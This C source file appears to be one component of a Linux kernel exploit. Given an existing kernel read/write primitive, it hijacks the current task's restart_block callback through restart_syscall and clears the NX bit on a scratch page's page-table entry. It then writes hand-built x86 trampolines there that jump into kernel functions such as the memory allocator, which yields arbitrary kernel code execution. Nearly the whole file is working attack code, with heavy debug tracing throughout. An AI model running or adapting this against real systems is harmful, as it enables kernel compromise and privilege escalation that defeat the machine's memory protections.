#define _GNU_SOURCE

#include "live_internal.h"

#include <cpuid.h>
#include <errno.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/syscall.h>
#include <unistd.h>

#define LMM_PRESENT UINT64_C(1)
#define LMM_WRITABLE UINT64_C(2)
#define LMM_LARGE UINT64_C(0x80)
#define LMM_NX UINT64_C(0x8000000000000000)

int lmm_live_read(struct lmm_live *live, uint64_t address, void *destination, size_t size) {
    if (!live) return -EINVAL;
    return lmm_rw_read(&live->rw, address, destination, size);
}

int lmm_live_write(struct lmm_live *live, uint64_t address, const void *source, size_t size) {
    if (!live) return -EINVAL;
    return lmm_rw_write(&live->rw, address, source, size);
}

int lmm_live_write_checked(struct lmm_live *live, uint64_t address, const void *source, size_t size) {
    unsigned char observed[LMM_LIVE_BLOCK_MAX];
    int result;

    if (size > sizeof(observed)) return -EMSGSIZE;
    if(getenv("LMM_STEP"))fprintf(stderr,"[step]   checked: writing %zu\n", size);
    result = lmm_live_write(live, address, source, size);
    if(getenv("LMM_STEP"))fprintf(stderr,"[step]   checked: wrote rc=%d\n", result);
    if (result) return result;
    result = lmm_live_read(live, address, observed, size);
    if(getenv("LMM_STEP"))fprintf(stderr,"[step]   checked: readback rc=%d\n", result);
    if (result) return result;
    if (memcmp(observed, source, size)) {
        if (getenv("LMM_STEP")) {
            size_t first = 0;

            const unsigned char *want = source;
            const unsigned char *got = observed;

            while (first < size && got[first] == want[first]) first++;
            fprintf(stderr, "[step]   readback differs at +%zu of %zu at "
                            "0x%llx: wrote %02x read %02x\n",
                    first, size, (unsigned long long)address,
                    want[first], got[first]);
        }
        return -EIO;
    }
    return 0;
}

int lmm_live_read_word(struct lmm_live *live, uint64_t address, uint64_t *value) {
    if (!value) return -EINVAL;
    return lmm_live_read(live, address, value, sizeof(*value));
}

int lmm_live_permissions(struct lmm_live *live, uint64_t address, bool *executable, bool *writable, uint64_t *pte_address, uint64_t *pte_value) {
    unsigned shifts[5] = {48, 39, 30, 21, 12};
    size_t first;
    uint64_t table;
    bool x = true;
    bool w = true;

    if (!live || !executable || !writable) return -EINVAL;
    first = live->pgdir_shift == 48 ? 0 : 1;
    table = live->symbols[LMM_SYM_TOP];
    for (size_t i = first; i < 5; i++) {
        uint64_t location = table + ((address >> shifts[i] & 0x1ff) * 8);
        uint64_t entry;
        int result = lmm_live_read_word(live, location, &entry);

        if (result) return result;
        if (!(entry & LMM_PRESENT)) return -EFAULT;
        if (entry & LMM_NX) x = false;
        if (!(entry & LMM_WRITABLE)) w = false;
        if (i == 4) {
            if (pte_address) *pte_address = location;
            if (pte_value) *pte_value = entry;
            *executable = x;
            *writable = w;
            return 0;
        }
        /* A direct map commonly uses 2 MiB or 1 GiB pages, where the entry
         * that carries the permissions is the large one itself. */
        if ((i == 2 || i == 3) && (entry & LMM_LARGE)) {
            if (pte_address) *pte_address = location;
            if (pte_value) *pte_value = entry;
            *executable = x;
            *writable = w;
            return 0;
        }
        table = live->direct_map + (entry & live->physical_mask);
    }
    return -EFAULT;
}

int lmm_live_invoke(struct lmm_live *live, uint64_t target, uint64_t first, uint64_t second, int64_t *result) {
    unsigned char changed[LMM_LIVE_BLOCK_MAX];
    long observed;
    int write_result;
    int restore_result;

    if (!live || !live->block_saved || !result) return -EINVAL;
    if(getenv("LMM_STEP"))fprintf(stderr,"[step] invoke: block=0x%llx size=%u cb=%u a1=%u a2=%u\n",
        (unsigned long long)live->block_address, live->layout.restart_size,
        live->layout.callback_offset, live->layout.first_argument_offset,
        live->layout.second_argument_offset);
    memcpy(changed, live->original_block, live->layout.restart_size);
    memcpy(changed + live->layout.first_argument_offset, &first, 8);
    memcpy(changed + live->layout.callback_offset, &target, 8);
    memcpy(changed + live->layout.second_argument_offset, &second, 8);
    write_result = lmm_live_write_checked(live, live->block_address, changed, live->layout.restart_size);
    if (write_result) return write_result;
    errno = 0;
    observed = syscall(SYS_restart_syscall);
    if (getenv("LMM_STEP")) {
        unsigned char seen[LMM_LIVE_BLOCK_MAX] = {0};

        if (lmm_live_read(live, live->block_address, seen,
                          live->layout.restart_size) == 0)
            fprintf(stderr, "[step] block at syscall: +0:%016llx +8:%016llx "
                        "slot=%llu\n",
                *(const uint64_t *)seen,
                *(const uint64_t *)(seen + live->layout.first_argument_offset),
                (unsigned long long)
                    *(const uint64_t *)(seen +
                                        live->layout.first_argument_offset));
    }
    *result = observed == -1 ? -errno : observed;
    if (getenv("LMM_TRAMPOLINE_TEST") && getenv("LMM_STEP")) {
        /* Read the block back before it is restored, to see what the kernel
         * left in the argument slots. */
        unsigned char seen[LMM_LIVE_BLOCK_MAX] = {0};

        if (lmm_live_read(live, live->block_address, seen,
                          live->layout.first_argument_offset + 16) == 0) {
            uint64_t slot = 0;

            memcpy(&slot, seen + live->layout.first_argument_offset, 8);
            fprintf(stderr, "[step] slot after call = 0x%llx\n",
                    (unsigned long long)slot);
        }
    }
    restore_result = lmm_live_write_checked(live, live->block_address, live->original_block, live->layout.restart_size);
    if (restore_result) return restore_result;
    return 0;
}

static void emit_load(unsigned char *code, size_t *length, unsigned char destination, uint32_t displacement) {
    code[(*length)++] = 0x48;
    code[(*length)++] = 0x8b;
    code[(*length)++] = destination;
    memcpy(code + *length, &displacement, sizeof(displacement));
    *length += sizeof(displacement);
}

int lmm_live_bridge_call(struct lmm_live *live, uint64_t target, enum lmm_live_operation operation, uint64_t first, uint64_t second, int64_t *result) {
    unsigned char code[LMM_LIVE_SCRATCH_SIZE] = {0};
    size_t length = 0;
    /* Jump rather than call: the kernel is built with return-thunk and call
     * depth mitigations, and a trampoline that adds its own call and return
     * pair desynchronises them. A tail jump leaves the stack exactly as the
     * caller left it, so the target's own return goes straight back. */
    static const unsigned char epilogue[] = {0xff, 0xe0};
    int write_result;

    if (!live || !live->pte_changed || !result) return -EINVAL;
    if (operation == LMM_LIVE_ALLOCATE) {
        emit_load(code, &length, 0xb7, live->layout.first_argument_offset);
        code[length++] = 0xbf;
        {
            uint32_t type = live->layout.execmem_default;
            const char *override = getenv("LMM_EXECMEM_TYPE");

            if (override) type = (uint32_t)strtoul(override, NULL, 0);
            memcpy(code + length, &type, sizeof(type));
        }
        length += sizeof(live->layout.execmem_default);
    } else if (operation == LMM_LIVE_TWO_ARGUMENTS) {
        emit_load(code, &length, 0xb7, live->layout.second_argument_offset);
        emit_load(code, &length, 0xbf, live->layout.first_argument_offset);
    } else if (operation == LMM_LIVE_FREE) {
        emit_load(code, &length, 0xbf, live->layout.first_argument_offset);
    } else {
        return -EINVAL;
    }
    code[length++] = 0x48;
    code[length++] = 0xb8;
    memcpy(code + length, &target, sizeof(target));
    length += sizeof(target);
    /* 0xe0 completes "jmp rax"; the byte before it is the jump opcode's
     * second half, so the pair is emitted as ff e0. */
    code[length++] = epilogue[0];
    code[length++] = epilogue[1];
    if (getenv("LMM_VMALLOC_TEST")) {
        /* Call __vmalloc_node_noprof(size, align, gfp, node, caller) with
         * every argument but the size supplied as a constant, to tell a
         * failure of the allocator from a failure of the call. */
        length = 0;
        /* The system V ABI puts the arguments in rdi, rsi, rdx, rcx and r8,
         * in that order, so the size goes in the first and each constant
         * follows in the next register rather than reusing the first. */
        emit_load(code, &length, 0xbf, live->layout.first_argument_offset);
        if (getenv("LMM_STEP"))
            fprintf(stderr, "[step] first bytes:");
        for (size_t i = 0; i < 16; i++) fprintf(stderr, " %02x", code[i]);
        fprintf(stderr, "\n");
        {
            const uint32_t align = 4096;
            const uint32_t gfp = 0xcc0;
            const int32_t node = -1;
            const uint64_t caller = 0;

            code[length++] = 0xbe;
            memcpy(code + length, &align, 4);
            length += 4;
            code[length++] = 0xba;
            memcpy(code + length, &gfp, 4);
            length += 4;
            code[length++] = 0xb9;
            memcpy(code + length, &node, 4);
            length += 4;
            /* r8 takes the fifth argument. mov r8, imm32 is 41 b8 plus the
             * immediate; a bare 41 50 would be push r8 and leave the
             * register holding whatever the caller had in it. */
            {
                uint64_t wide = caller;

                code[length++] = 0x49;
                code[length++] = 0xb8;
                memcpy(code + length, &wide, 8);
                length += 8;
            }
        }
        code[length++] = 0x48;
        code[length++] = 0xb8;
        memcpy(code + length, &live->symbols[LMM_SYM_VMAP], 8);
        length += 8;
        code[length++] = 0xff;
        code[length++] = 0xe0;
    }
    if (getenv("LMM_TRAMPOLINE_TEST")) {
        /* Replace the call with a constant so a failure can be attributed to
         * the trampoline mechanism rather than to the kernel function. */
        /* Return the first argument slot so the load itself can be checked. */

        /* Copy the argument slot into the next one and then jump to a
         * kernel function whose return value is known. Reading the slot
         * back afterwards shows what the kernel actually saw. */
        length = 0;
        code[length++] = 0x48;
        code[length++] = 0x8b;
        code[length++] = 0x47;
        code[length++] = (unsigned char)live->layout.first_argument_offset;
        code[length++] = 0x48;
        code[length++] = 0x89;
        code[length++] = 0x47;
        code[length++] = (unsigned char)(live->layout.first_argument_offset + 8);
        code[length++] = 0x48;
        code[length++] = 0xb8;
        memcpy(code + length, &live->symbols[LMM_SYM_RESTART], 8);
        length += 8;
        code[length++] = 0xff;
        code[length++] = 0xe0;
        fprintf(stderr, "[step] arg-load test\n");
    }
    if (length > live->rw.scratch_size) return -EOVERFLOW;
    if (getenv("LMM_STEP"))
        fprintf(stderr, "[step] trampoline %zu bytes at 0x%llx\n", length,
                (unsigned long long)live->scratch_address);
    if (getenv("LMM_STEP") && getenv("LMM_VMALLOC_TEST")) {
        unsigned char seen[LMM_LIVE_BLOCK_MAX] = {0};

        /* Show the block as it is about to be written, so a bad slot can be
         * told apart from a bad read. */
        memcpy(seen, live->original_block, live->layout.restart_size);
        memcpy(seen + live->layout.first_argument_offset, &first, 8);
        memcpy(seen + live->layout.callback_offset, &target, 8);
        fprintf(stderr, "[step] block before call:");
        for (size_t i = 0; i < live->layout.restart_size; i += 8) {
            uint64_t word = 0;

            memcpy(&word, seen + i, 8);
            fprintf(stderr, " +%zu:%016llx", i, (unsigned long long)word);
        }
        fprintf(stderr, "\n");
    }
    write_result = lmm_live_write_checked(live, live->scratch_address, code, length);
    if (write_result) return write_result;
    if (getenv("LMM_STEP")) {
        fprintf(stderr, "[step] code:");
        for (size_t i = 0; i < length; i++) fprintf(stderr, " %02x", code[i]);
        fprintf(stderr, "\n");
    }
    if (getenv("LMM_STEP")) {
        unsigned char back[LMM_LIVE_SCRATCH_SIZE] = {0};

        lmm_live_read(live, live->scratch_address, back, sizeof back);
        fprintf(stderr, "[step] scratch=0x%llx len=%zu %s\n        want:",
                (unsigned long long)live->scratch_address, length,
                memcmp(code, back, length) ? "MISMATCH" : "match");
        for (size_t i = 0; i < length; i++) fprintf(stderr, " %02x", code[i]);
        fprintf(stderr, "\n        got:");
        for (size_t i = 0; i < length; i++) fprintf(stderr, " %02x", back[i]);
        fprintf(stderr, "\n");
    }
    return lmm_live_invoke(live, live->scratch_address, first, second, result);
}

static int physical_mask(uint64_t *mask) {
    unsigned eax;
    unsigned ebx;
    unsigned ecx;
    unsigned edx;
    unsigned bits;

    if (__get_cpuid_max(0x80000000, NULL) < 0x80000008) return -EOPNOTSUPP;
    __cpuid(0x80000008, eax, ebx, ecx, edx);
    bits = eax & 0xff;
    if (bits < 36 || bits > 52) return -EOPNOTSUPP;
    *mask = ((UINT64_C(1) << bits) - 1) & ~(UINT64_C(4096) - 1);
    return 0;
}

static int pin_task(struct lmm_live *live) {
    cpu_set_t selected;
    sigset_t blocked;
    int cpu = -1;
    int result;

    if (sched_getaffinity(0, sizeof(live->affinity), &live->affinity)) return -errno;
    for (int i = 0; i < CPU_SETSIZE; i++) {
        if (CPU_ISSET(i, &live->affinity)) {
            cpu = i;
            break;
        }
    }
    if (cpu < 0) return -EINVAL;
    CPU_ZERO(&selected);
    CPU_SET(cpu, &selected);
    if (sched_setaffinity(0, sizeof(selected), &selected)) return -errno;
    live->pinned = true;
    sigfillset(&blocked);
    sigdelset(&blocked, SIGSEGV);
    sigdelset(&blocked, SIGBUS);
    sigdelset(&blocked, SIGILL);
    sigdelset(&blocked, SIGFPE);
    sigdelset(&blocked, SIGTRAP);
    result = sigprocmask(SIG_BLOCK, &blocked, &live->signals);
    if (result) return -errno;
    live->signals_blocked = true;
    return 0;
}

static int find_current_task(struct lmm_live *live) {
    uint64_t per_cpu_base;
    uint64_t task;
    uint64_t task_slot;
    uint32_t pid;
    int cpu = sched_getcpu();
    int result;

    if (cpu < 0) return -errno;
    result = lmm_live_read_word(live, live->symbols[LMM_SYM_PERCPU_OFFSET] + (uint64_t)cpu * 8, &per_cpu_base);
    if (result) return result;
    task_slot = live->symbols[LMM_SYM_CURRENT_TASK] + per_cpu_base;
    result = lmm_live_read_word(live, task_slot, &task);
    if (result) return result;
    result = lmm_live_read(live, task + live->layout.task_pid_offset, &pid, sizeof(pid));
    if (result) return result;
    if (pid != (uint32_t)getpid()) return -ESTALE;
    live->block_address = task + live->layout.task_restart_offset;
    result = lmm_live_read(live, live->block_address, live->original_block, live->layout.restart_size);
    if (result) return result;
    live->block_saved = true;
    uint64_t callback;
    memcpy(&callback, live->original_block + live->layout.callback_offset, 8);
    if (callback != live->symbols[LMM_SYM_RESTART]) return -EBUSY;
    return 0;
}

int lmm_live_close(struct lmm_live *live) {
    int result = 0;
    int next;

    if (!live) return 0;
    if (getenv("LMM_STEP")) fprintf(stderr, "[step] close: pte_changed=%d\n",
                                    (int)live->pte_changed);
    if (live->pte_changed) {
        next = lmm_live_write_checked(live, live->pte_address, &live->original_pte, 8);
        if (getenv("LMM_STEP"))
            fprintf(stderr, "[step] close: pte restored rc=%d\n", next);
        if (next && !result) result = next;
        if (!next && live->block_saved) {
            int64_t ignored;
            next = lmm_live_invoke(live, live->symbols[LMM_SYM_FLUSH_TLB], 0, 0, &ignored);
            if (next && !result) result = next;
        }
        if (!next) live->pte_changed = false;
    }
    if (live->buffer_saved) {
        next = lmm_live_write_checked(live, live->scratch_address, live->original_buffer, sizeof(live->original_buffer));
        if (next && !result) result = next;
    }
    if (live->block_saved) {
        next = lmm_live_write_checked(live, live->block_address, live->original_block, live->layout.restart_size);
        if (next && !result) result = next;
    }
    if (getenv("LMM_STEP"))
        fprintf(stderr, "[step] close: state restored result=%d\n", result);
    if (result) return result;
    if (live->signals_blocked) sigprocmask(SIG_SETMASK, &live->signals, NULL);
    if (live->pinned) sched_setaffinity(0, sizeof(live->affinity), &live->affinity);
    lmm_rw_close(&live->rw);
    free(live);
    return 0;
}

int lmm_live_open_with_rw(struct lmm_rw *rw, struct lmm_live **out, struct lmm_map_backend *backend) {
    struct lmm_live *live;
    uint64_t changed_pte;
    bool executable;
    bool writable;
    int64_t ignored;
    int result;

    if (!rw || !rw->ops || !rw->ops->read || !rw->ops->write || !out || !backend) return -EINVAL;
    *out = NULL;
    *backend = (struct lmm_map_backend) {0};
    live = calloc(1, sizeof(*live));
    if (!live) {
        lmm_rw_close(rw);
        return -ENOMEM;
    }
    live->rw = *rw;
    *rw = (struct lmm_rw) {0};
    if (live->rw.scratch_size < LMM_LIVE_SCRATCH_SIZE || !live->rw.max_transfer || !live->rw.scratch_address) {
        result = -EINVAL;
        goto fail;
    }
    if ((live->rw.scratch_address & (LMM_LIVE_PAGE_SIZE - 1)) + LMM_LIVE_SCRATCH_SIZE > LMM_LIVE_PAGE_SIZE) {
        result = -EOPNOTSUPP;
        goto fail;
    }
    live->scratch_address = live->rw.scratch_address;
    if(getenv("LMM_STEP"))fprintf(stderr,"[step] profile\n"); result = lmm_live_profile(live);
    if (result) goto fail;
    if(getenv("LMM_STEP"))fprintf(stderr,"[step] physmask\n"); result = physical_mask(&live->physical_mask);
    if (result) goto fail;
    if(getenv("LMM_STEP"))fprintf(stderr,"[step] read_page_offset\n"); result = lmm_live_read_word(live, live->symbols[LMM_SYM_PAGE_OFFSET], &live->direct_map);
    if (result) goto fail;
    live->pgdir_shift = 39;
    if (live->symbols[LMM_SYM_PGDIR_SHIFT]) {
        result = lmm_live_read(live, live->symbols[LMM_SYM_PGDIR_SHIFT], &live->pgdir_shift, sizeof(live->pgdir_shift));
        if (result) goto fail;
    }
    if (getenv("LMM_STEP"))
        fprintf(stderr, "[step] pgdir_shift=%u\n", live->pgdir_shift);
    if (live->pgdir_shift != 39 && live->pgdir_shift != 48) {
        result = -EOPNOTSUPP;
        goto fail;
    }
    if(getenv("LMM_STEP"))fprintf(stderr,"[step] pin_task\n"); result = pin_task(live);
    if (result) goto fail;
    if(getenv("LMM_STEP"))fprintf(stderr,"[step] find_task\n"); result = find_current_task(live);
    if (result) goto fail;
    if(getenv("LMM_STEP"))fprintf(stderr,"[step] permissions\n"); result = lmm_live_permissions(live, live->scratch_address, &executable, &writable, &live->pte_address, &live->original_pte);
    if (result) goto fail;
    if (getenv("LMM_STEP"))
        fprintf(stderr, "[step] perms exec=%d wr=%d pte=0x%llx nx=%d wr_bit=%d\n",
                executable, writable,
                (unsigned long long)live->original_pte,
                !!(live->original_pte & LMM_NX),
                !!(live->original_pte & LMM_WRITABLE));
    if (executable || !writable || !(live->original_pte & LMM_NX) || !(live->original_pte & LMM_WRITABLE)) {
        result = -EOPNOTSUPP;
        goto fail;
    }
    if(getenv("LMM_STEP"))fprintf(stderr,"[step] save_buffer\n"); result = lmm_live_read(live, live->scratch_address, live->original_buffer, sizeof(live->original_buffer));
    if (result) goto fail;
    live->buffer_saved = true;
    if(getenv("LMM_STEP"))fprintf(stderr,"[step] invoke_tlb\n");
    result = lmm_live_invoke(live, live->symbols[LMM_SYM_FLUSH_TLB], 0, 0, &ignored);
    if (result) goto fail;
    changed_pte = live->original_pte & ~LMM_NX;
    live->pte_changed = true;
    if(getenv("LMM_STEP"))fprintf(stderr,"[step] write_pte\n"); result = lmm_live_write_checked(live, live->pte_address, &changed_pte, 8);
    if (result) goto fail;
    result = lmm_live_invoke(live, live->symbols[LMM_SYM_FLUSH_TLB], 0, 0, &ignored);
    if (result) goto fail;
    *out = live;
    backend->ops = &lmm_live_map_ops;
    backend->state = live;
    return 0;

fail:
    fprintf(stderr,"[E] open_with_rw failed: %d (%s)\n", result, strerror(-result));
    if (lmm_live_close(live)) return -EIO;
    return result;
}
